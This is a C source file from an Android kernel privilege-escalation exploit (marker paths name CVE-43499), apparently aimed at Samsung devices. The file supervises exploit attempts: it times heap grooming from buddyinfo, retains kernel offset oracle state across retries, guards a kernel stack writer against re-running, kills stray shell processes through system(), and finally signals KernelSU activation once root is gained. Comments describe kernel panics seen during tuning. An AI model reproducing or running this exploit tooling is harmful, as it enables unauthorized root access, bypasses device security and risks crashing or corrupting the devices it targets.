#include "common.h"

#ifndef DEFAULT_EXPLOIT_ATTEMPTS
#if defined(APP_PAYLOAD) && APP_PAYLOAD
#define DEFAULT_EXPLOIT_ATTEMPTS 24
#else
#define DEFAULT_EXPLOIT_ATTEMPTS 16
#endif
#endif
#define DEFAULT_PSELECT_DELAY_USEC 20000
#ifndef DEFAULT_ATTEMPT_TIMEOUT_SEC
/* 90 s was far too short for the real work on this device and it was silently costing us runs.
 * Measured on RFCWC0G1Z1J: the KernelSnitch/mm reclaim alone ran past 850 s ('controlled mm
 * group attempt=39' and still climbing), so a 90 s budget killed the payload mid-groom. The
 * symptom was a payload that appeared to 'stop' at a fixed diag line count (3, 123, 232) - those
 * were not real failures, they were SIGKILL from this timeout, which is why the stop point
 * appeared to track how long we had waited rather than what the code was doing.
 * The 900 s upper clamp had the same effect even when the env var was honoured. */
#define DEFAULT_ATTEMPT_TIMEOUT_SEC 1800
#endif
#ifndef DEFAULT_ATTEMPT_MAX_TIMEOUT_SEC
#define DEFAULT_ATTEMPT_MAX_TIMEOUT_SEC 3600
#endif
#ifndef DEFAULT_P0_ATTEMPT_TIMEOUT_SEC
#define DEFAULT_P0_ATTEMPT_TIMEOUT_SEC 20
#endif
#define APP_MIN_BOOT_UPTIME_SEC 120

#if defined(APP_PAYLOAD) && defined(SLIDE_P0_OFFSET_CANDIDATES)
struct app_p0_shared_state {
  atomic_int dirty;
  atomic_int slide_ready;
  atomic_int p0_ready;
  atomic_int writer_started;
  _Atomic uintptr_t offset;
  _Atomic uintptr_t gate_page_struct;
  _Atomic uintptr_t probe_page_struct;
};

static struct app_p0_shared_state *app_p0_state;

static void rmg_mark_writer_ran(void);

void app_publish_p0_offset(uintptr_t offset) {
  if (!app_p0_state) {
    return;
  }
  atomic_store(&app_p0_state->gate_page_struct, p0_gate_page_struct);
  atomic_store(&app_p0_state->probe_page_struct, p0_probe_page_struct);
  atomic_store(&app_p0_state->offset, offset);
  atomic_store(&app_p0_state->p0_ready, 1);
  atomic_store(&app_p0_state->slide_ready, 1);
}

void app_publish_slide_ready(void) {
  if (app_p0_state) {
    atomic_store(&app_p0_state->slide_ready, 1);
  }
}

void app_publish_p0_dirty(void) {
  if (!app_p0_state) {
    return;
  }
  atomic_store(&app_p0_state->gate_page_struct, p0_gate_page_struct);
  atomic_store(&app_p0_state->probe_page_struct, p0_probe_page_struct);
  atomic_store(&app_p0_state->dirty, 1);
}

void app_publish_writer_started(void) {
  if (app_p0_state) {
    atomic_store(&app_p0_state->writer_started, 1);
  }
  rmg_mark_writer_ran();
}

#endif

/*
 * Boot-scoped writer guard (2026-08-27 round 5, panic postmortem).
 *
 * Once the stack writer has run, the kernel's futex/pipe state for this
 * attempt is dirty. The anonymous app_p0_state guard only stops retries
 * inside ONE supervisor process — but the app relaunches the payload
 * every ~20s, and each fresh process happily fast-forwards back to the
 * writer stage (retained slide/P0 state) and fires it again at the
 * already-corrupted kernel. Observed 2026-08-27 ~02:43: repeated writer
 * runs within one boot ended in a kernel panic. Persist a boot_id-
 * stamped marker so every later launch of the same boot refuses BEFORE
 * running anything dangerous; a reboot resets boot_id and re-arms.
 */
#define RMG_WRITER_MARKER_PATH "/data/local/tmp/.cve43499-writer-ran"

static int rmg_read_boot_id(char *out, size_t n) {
  FILE *f = fopen("/proc/sys/kernel/random/boot_id", "r");
  if (!f) {
    return 0;
  }
  if (!fgets(out, (int)n, f)) {
    fclose(f);
    return 0;
  }
  fclose(f);
  out[strcspn(out, "\r\n")] = '\0';
  return out[0] != '\0';
}

static void rmg_mark_writer_ran(void) {
  char boot_id[64];
  if (!rmg_read_boot_id(boot_id, sizeof(boot_id))) {
    return;
  }
  FILE *f = fopen(RMG_WRITER_MARKER_PATH, "w");
  if (!f) {
    return;
  }
  fprintf(f, "%s\n", boot_id);
  fclose(f);
}

static int rmg_writer_ran_this_boot(void) {
  char boot_id[64];
  char marked[128] = {0};
  if (!rmg_read_boot_id(boot_id, sizeof(boot_id))) {
    return 0;
  }
  FILE *f = fopen(RMG_WRITER_MARKER_PATH, "r");
  if (!f) {
    return 0;
  }
  if (!fgets(marked, sizeof(marked), f)) {
    fclose(f);
    return 0;
  }
  fclose(f);
  marked[strcspn(marked, "\r\n")] = '\0';
  return strcmp(marked, boot_id) == 0;
}

static int env_int(const char *name, int fallback, int min, int max) {
  const char *value = getenv(name);
  if (!value || !*value) {
    return fallback;
  }

  char *end = NULL;
  errno = 0;
  long parsed = strtol(value, &end, 0);
  if (errno || end == value || *end || parsed < min || parsed > max) {
    return fallback;
  }
  return (int)parsed;
}

static int attempt_delay_usec(int base_delay, int attempt) {
#if defined(APP_PAYLOAD_ATTEMPT_DELAYS_USEC)
  static const int delays[] = {
    APP_PAYLOAD_ATTEMPT_DELAYS_USEC
  };
  (void)base_delay;
  int count = (int)(sizeof(delays) / sizeof(delays[0]));
  int delay = delays[(attempt - 1) % count];
#else
#if defined(APP_PAYLOAD) && APP_PAYLOAD
  static const int offsets[] = {
    5000, 0, 10000, 30000, -5000, 20000, 15000, 25000,
  };
#else
  static const int offsets[] = {
    0, 10000, 30000, 5000, 20000, -5000, 40000, 15000,
  };
#endif
  int count = (int)(sizeof(offsets) / sizeof(offsets[0]));
  int delay = base_delay + offsets[(attempt - 1) % count];
#endif
  return delay < 0 ? 0 : delay;
}

/* Order-3+ free pages across all zones — the boot-time allocation storm
 * (zygote preload, system_server warmup, vendor init) keeps this number
 * moving; once it settles the buddy allocator is predictable again. */
static long long buddy_high_order_free(void) {
  FILE *f = fopen("/proc/buddyinfo", "r");
  if (!f) {
    return -1;
  }
  char line[512];
  long long total = -1;
  while (fgets(line, sizeof(line), f)) {
    /* Line: "Node N, zone Z, o0 o1 ... o10" — take the LAST 11 integers
     * so node/zone labels and punctuation never pollute the counts. */
    unsigned long long tokens[24];
    int filled = 0;
    const char *p = line;
    while (*p && filled < 24) {
      char *end = NULL;
      unsigned long long v = strtoull(p, &end, 10);
      if (end == p) {
        p++;
        continue;
      }
      tokens[filled++] = v;
      p = end;
    }
    if (filled >= 11) {
      if (total < 0) {
        total = 0;
      }
      for (int i = filled - 11 + 3; i < filled; ++i) {
        total += (long long)tokens[i];
      }
    }
  }
  fclose(f);
  return total;
}

static time_t boot_quiet_gate_sec(void) {
  /* The app's settle gate and this one are one decision: the app hands
   * its chosen floor down so a deliberate early start does not then sit
   * out the remainder of a compile-time window. Bounded above by the
   * compiled default, so an environment can only shorten the wait. */
  return (time_t)env_int("P0_MIN_BOOT_UPTIME_SEC",
                         APP_MIN_BOOT_UPTIME_SEC, 0,
                         APP_MIN_BOOT_UPTIME_SEC);
}

static void wait_for_boot_quiet_window(void) {
#if defined(APP_PAYLOAD) && APP_PAYLOAD
  struct timespec uptime;
  SYSCHK(clock_gettime(CLOCK_BOOTTIME, &uptime));
  time_t gate_sec = boot_quiet_gate_sec();
  if (uptime.tv_sec >= gate_sec) {
    pr_info("boot allocator quiet window already met gate=%lld uptime=%lld\n",
            (long long)gate_sec, (long long)uptime.tv_sec);
    return;
  }
  time_t wait_sec = gate_sec - uptime.tv_sec;
  pr_info("waiting for boot allocator quiet window gate=%lld seconds=%lld "
          "uptime=%lld\n",
          (long long)gate_sec, (long long)wait_sec, (long long)uptime.tv_sec);

  /* Measured quietness: instead of blind-sleeping to the 120s constant,
   * watch the high-order buddy free counts settle. Three consecutive
   * identical samples 2s apart mean the boot allocation storm is over.
   * Sampling runs DURING the floor sleep (exit requires now >= floor),
   * so stability evidence accumulates while we wait — the floor is pure
   * belt-and-suspenders and the old constant remains the cap, so this
   * can only ever wait LESS. */
  static const time_t QUIET_FLOOR_SEC = 60;
  static const int QUIET_STABLE_SAMPLES = 3;
  time_t floor_sec = gate_sec < QUIET_FLOOR_SEC ? gate_sec : QUIET_FLOOR_SEC;
  long long prev = -1;
  int stable = 0;
  struct timespec now_ts;
  for (int poll = 0; poll < 45; ++poll) {
    clock_gettime(CLOCK_BOOTTIME, &now_ts);
    if (now_ts.tv_sec >= gate_sec) {
      return; /* cap reached - old behavior would have exited here */
    }
    if (now_ts.tv_sec >= floor_sec && stable >= QUIET_STABLE_SAMPLES) {
      pr_info("boot allocator quiet (buddy stable) uptime=%lld\n",
              (long long)now_ts.tv_sec);
      return;
    }
    long long now = buddy_high_order_free();
    if (now < 0) {
      break; /* buddyinfo unreadable — fall back to the blind window */
    }
    /* Exact equality only: the drift-tolerance variant (<=2 pages)
     * started the exploit at uptime 33 and panicked in the controlled-mm
     * grind — early churn is exactly what this gate exists to avoid.
     * Equality rarely fires on F946B, which is ACCEPTABLE: the cap keeps
     * old behavior and the floor-overlap still saves the tail. */
    if (prev >= 0 && now == prev) {
      stable++;
    } else {
      stable = 0;
    }
    prev = now;
    sleep(2);
  }
  while (wait_sec > 0) {
    wait_sec = sleep((unsigned int)wait_sec);
  }
#endif
}

/*
 * Exploit-session mutex. The auto-root app, a manual adb run and any
 * retry wrapper can all try to start a payload session in the same boot;
 * two concurrent sessions churn shared kernel state and are the most
 * reliable way to panic the device mid-choreography (observed on F946B).
 * The first constructor to grab this lock owns the whole attempt window
 * and holds the fd for its lifetime; every later one exits quietly.
 */
#define EXPLOIT_SESSION_LOCK_PATH "/data/local/tmp/.cve43499-exploit.lock"

static int exploit_session_lock(void) {
  int fd = open(EXPLOIT_SESSION_LOCK_PATH, O_RDWR | O_CREAT | O_CLOEXEC,
                0644);
  if (fd < 0) {
    /* Cannot even create the lock file: run anyway, matching legacy
     * behavior for restricted contexts. */
    return 1;
  }
  if (flock(fd, LOCK_EX | LOCK_NB) != 0) {
    close(fd);
    pr_warning("another exploit session is already running; exiting\n");
    return 0;
  }
  /* fd intentionally left open (and locked) for the process lifetime. */
  return 1;
}

__attribute__((constructor)) static void load(void) {
  static int started;
  if (started) {
    return;
  }
  started = 1;
  set_unbuffer();
#if defined(RMG_PIN_TEST_PRIME)
  rmg_resolve_pinned_core();
#endif

  /* Skip the exploit when KernelSU is already active this boot. The
   * reboot-syscall probe needs CAP_SYS_BOOT and returns EPERM from the
   * app/shell domain even when the module is loaded, so also consult the
   * boot-scoped active marker written by the daemon after activation. */
  if (ksu_already_active() || ksu_active_this_boot()) {
    pr_success("KernelSU already active this boot; skipping exploit\n");
    return;
  }

  if (!exploit_session_lock()) {
    return;
  }

  /* Work-dir hygiene. Order matters:
   *  - diagnose first so the log captures the pre-heal state;
   *  - heal is best-effort (no-op from unprivileged domains under
   *    enforcing policy; the daemon and keeper repeat it from contexts
   *    where relabeling succeeds);
   *  - stale cleanup runs before exploitation so previous-boot state can
   *    never leak into this attempt. Its contract guarantees current-
   *    boot anti-double-root state is never touched (see
   *    workdir_hygiene.h). */
  rmg_diagnose_work_dir();
  rmg_heal_work_dir();
  rmg_cleanup_stale_runtime_artifacts();

  wait_for_boot_quiet_window();

  int max_attempts = env_int(
      "EXPLOIT_ATTEMPTS", DEFAULT_EXPLOIT_ATTEMPTS, 1, 64);
  int base_delay = env_int(
      "PSELECT_DELAY_USEC", DEFAULT_PSELECT_DELAY_USEC, 0, 1000000);
  int attempt_timeout_sec = env_int(
      "EXPLOIT_ATTEMPT_TIMEOUT_SEC", DEFAULT_ATTEMPT_TIMEOUT_SEC, 5,
      DEFAULT_ATTEMPT_MAX_TIMEOUT_SEC);
  int p0_attempt_timeout_sec = env_int(
      "P0_ATTEMPT_TIMEOUT_SEC", DEFAULT_P0_ATTEMPT_TIMEOUT_SEC, 5,
      attempt_timeout_sec);
  if (p0_attempt_timeout_sec > attempt_timeout_sec) {
    p0_attempt_timeout_sec = attempt_timeout_sec;
  }
  if (getenv("SLIDE_ONLY")) {
    max_attempts = 1;
  }

#if defined(APP_PAYLOAD) && defined(SLIDE_P0_OFFSET_CANDIDATES)
  app_p0_state = mmap(NULL, sizeof(*app_p0_state), PROT_READ | PROT_WRITE,
                      MAP_SHARED | MAP_ANONYMOUS, -1, 0);
  if (app_p0_state == MAP_FAILED) {
    pr_error("app p0 shared state mmap failed errno=%d\n", errno);
    _exit(1);
  }
  /* Boot-scoped writer guard: a previous launch THIS BOOT already ran
   * the stack writer, so the kernel state is dirty. Refuse before any
   * dangerous stage; the app's reboot ladder gets a fresh boot_id. */
  if (rmg_writer_ran_this_boot()) {
    pr_error("stack writer already ran this boot (durable marker); "
             "refusing re-run; reboot required\n");
    _exit(3);
  }
#endif

  unsetenv("LD_PRELOAD");
  char *argv[] = {"preload.so", NULL};

  pr_success("preload supervisor pid=%d attempts=%d base_delay=%d "
             "p0_timeout=%d timeout=%d\n",
             getpid(), max_attempts, base_delay, p0_attempt_timeout_sec,
             attempt_timeout_sec);

  for (int attempt = 1; attempt <= max_attempts; attempt++) {
    int delay_usec = attempt_delay_usec(base_delay, attempt);
#if defined(APP_PAYLOAD) && defined(SLIDE_P0_OFFSET_CANDIDATES)
    /* v45-attempt-reset: a previous attempt left the shared writer flag
     * set, which would make this attempt's fresh child skip the writer
     * stage. Clear it; the boot-stamped marker still blocks a second
     * writer run in the same boot. */
    atomic_store(&app_p0_state->writer_started, 0);
    /* Release pipe pages held by orphans of the previous attempt: leaked
     * uid-2000 shells with >100 fds, and our own stale keepers (comm
     * cve43499-*). They would otherwise hold p0 references across
     * attempts and skew the next groom. */
    (void)system("for p in /proc/[0-9]*; do "
                 "  [ \"$p\" = \"/proc/$PPID\" ] && continue; "
                 "  u=$(stat -c '%u' $p 2>/dev/null); "
                 "  [ \"$u\" != \"2000\" ] && continue; "
                 "  comm=$(cat $p/comm 2>/dev/null); "
                 "  n=$(ls $p/fd 2>/dev/null | wc -l); "
                 "  case \"$comm\" in cve43499*) "
                 "    kill -9 $(basename $p) 2>/dev/null; continue;; esac; "
                 "  [ \"$n\" -gt 100 ] && kill -9 $(basename $p) 2>/dev/null; "
                 "done 2>/dev/null");
#endif
    pid_t child = SYSCHK(fork());
    if (child == 0) {
      SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
      if (getppid() == 1) {
        _exit(1);
      }
      char delay[16];
      char attempt_text[16];
      snprintf(delay, sizeof(delay), "%d", delay_usec);
      snprintf(attempt_text, sizeof(attempt_text), "%d", attempt);
      SYSCHK(setenv("PSELECT_DELAY_USEC", delay, 1));
      SYSCHK(setenv("S23_SUPERVISOR_ATTEMPT", attempt_text, 1));
#if defined(APP_PAYLOAD) && defined(SLIDE_P0_OFFSET_CANDIDATES)
      const char *forced_offset = getenv("SLIDE_P0_OFFSET");
      if (forced_offset) {
        pr_success("exploit attempt=%d/%d pid=%d delay=%d p0_offset=%s\n",
                   attempt, max_attempts, getpid(), delay_usec,
                   forced_offset);
      } else {
        pr_success("exploit attempt=%d/%d pid=%d delay=%d p0_offset=scan\n",
                   attempt, max_attempts, getpid(), delay_usec);
      }
#else
      pr_success("exploit attempt=%d/%d pid=%d delay=%d\n",
                 attempt, max_attempts, getpid(), delay_usec);
#endif
      _exit(run_exploit(1, argv));
    }

    int status = 0;
    pid_t waited = 0;
    struct timespec started;
    SYSCHK(clock_gettime(CLOCK_MONOTONIC, &started));
    for (;;) {
      waited = waitpid(child, &status, WNOHANG);
      if (waited == child) {
        break;
      }
      if (waited < 0 && errno != EINTR) {
        break;
      }

      struct timespec now;
      SYSCHK(clock_gettime(CLOCK_MONOTONIC, &now));
      time_t elapsed = now.tv_sec - started.tv_sec;
      int timeout_sec = attempt_timeout_sec;
#if defined(APP_PAYLOAD) && defined(SLIDE_P0_OFFSET_CANDIDATES)
      if (!getenv("SLIDE_P0_OFFSET") &&
          !atomic_load(&app_p0_state->slide_ready)) {
        timeout_sec = p0_attempt_timeout_sec;
      }
#endif
      if (elapsed >= timeout_sec) {
        pr_warning("exploit attempt=%d/%d timeout pid=%d seconds=%d\n",
                   attempt, max_attempts, child, timeout_sec);
        SYSCHK(kill(child, SIGKILL));
        do {
          waited = waitpid(child, &status, 0);
        } while (waited < 0 && errno == EINTR);
        break;
      }
      usleep(100000);
    }
    if (waited < 0) {
      pr_error("waitpid attempt=%d pid=%d errno=%d\n",
               attempt, child, errno);
    }
    if (waited == child && WIFEXITED(status) && WEXITSTATUS(status) == 0) {
      pr_success("exploit completed attempt=%d/%d\n", attempt, max_attempts);
      /* Root is installed and the UMH daemon is up. Ask its activation
       * watcher to run KernelSU late-load + module activation from the
       * daemon's root context (shell-domain clients lose daemon-socket
       * access once SELinux re-enforces). */
      ksu_signal_activation();
      return;
    }

#if defined(APP_PAYLOAD) && defined(SLIDE_P0_OFFSET_CANDIDATES)
    /* v44-retry-fix */
    int __v44_exit_code = WIFEXITED(status) ? WEXITSTATUS(status) : -1;
    if (__v44_exit_code == 2) {
      pr_info("attempt=%d lost pselect race; retrying\n", attempt);
      /* fall through to the retry path (delay + next iteration) */
    } else if (atomic_load(&app_p0_state->writer_started)) {
      pr_error("stack writer ran; refusing retry on this boot "
               "(exit=%d)\n", __v44_exit_code);
      break;
    }
#endif

#if defined(APP_PAYLOAD) && defined(SLIDE_P0_OFFSET_CANDIDATES)
    if (!getenv("SLIDE_P0_OFFSET") &&
        atomic_load(&app_p0_state->p0_ready)) {
#if defined(APP_REQUIRE_FRESH_P0_SESSION) && APP_REQUIRE_FRESH_P0_SESSION
      pr_error("fresh P0 session was consumed by the failed child; "
               "refusing cross-process retry, reboot required\n");
      break;
#else
      uintptr_t offset = atomic_load(&app_p0_state->offset);
      uintptr_t gate_page = atomic_load(&app_p0_state->gate_page_struct);
      uintptr_t probe_page = atomic_load(&app_p0_state->probe_page_struct);
      char offset_arg[16];
      char gate_page_arg[24];
      char probe_page_arg[24];
      snprintf(offset_arg, sizeof(offset_arg), "0x%zx", offset);
      snprintf(gate_page_arg, sizeof(gate_page_arg), "0x%zx", gate_page);
      snprintf(probe_page_arg, sizeof(probe_page_arg), "0x%zx", probe_page);
      SYSCHK(setenv("SLIDE_P0_OFFSET", offset_arg, 1));
      SYSCHK(setenv("P0_GATE_PAGE_STRUCT", gate_page_arg, 1));
      SYSCHK(setenv("P0_PROBE_PAGE_STRUCT", probe_page_arg, 1));
      pr_success("supervisor retained p0_offset=%s gate=%s probe=%s\n",
                 offset_arg, gate_page_arg, probe_page_arg);
#endif
#if defined(APP_REQUIRE_FRESH_P0_SESSION) && APP_REQUIRE_FRESH_P0_SESSION
    } else if (!getenv("SLIDE_P0_OFFSET") &&
               atomic_load(&app_p0_state->dirty)) {
      pr_error("p0 oracle dirtied before slide discovery; refusing unsafe retry\n");
#else
    } else if (atomic_load(&app_p0_state->dirty)) {
      pr_error("p0 oracle state dirty or uncertain; refusing unsafe retry\n");
#endif
      break;
    }
#endif

    if (WIFSIGNALED(status)) {
      pr_warning("exploit attempt=%d/%d terminated signal=%d\n",
                 attempt, max_attempts, WTERMSIG(status));
    } else {
      pr_warning("exploit attempt=%d/%d failed status=%d\n",
                 attempt, max_attempts,
                  WIFEXITED(status) ? WEXITSTATUS(status) : status);
    }
#if defined(APP_PAYLOAD) && APP_PAYLOAD
    if (attempt < max_attempts) {
      pr_info("safe retry quiet delay seconds=5\n");
      sleep(5);
    }
#endif
  }

  pr_error("exploit failed after %d independent attempts\n", max_attempts);
  _exit(1);
}
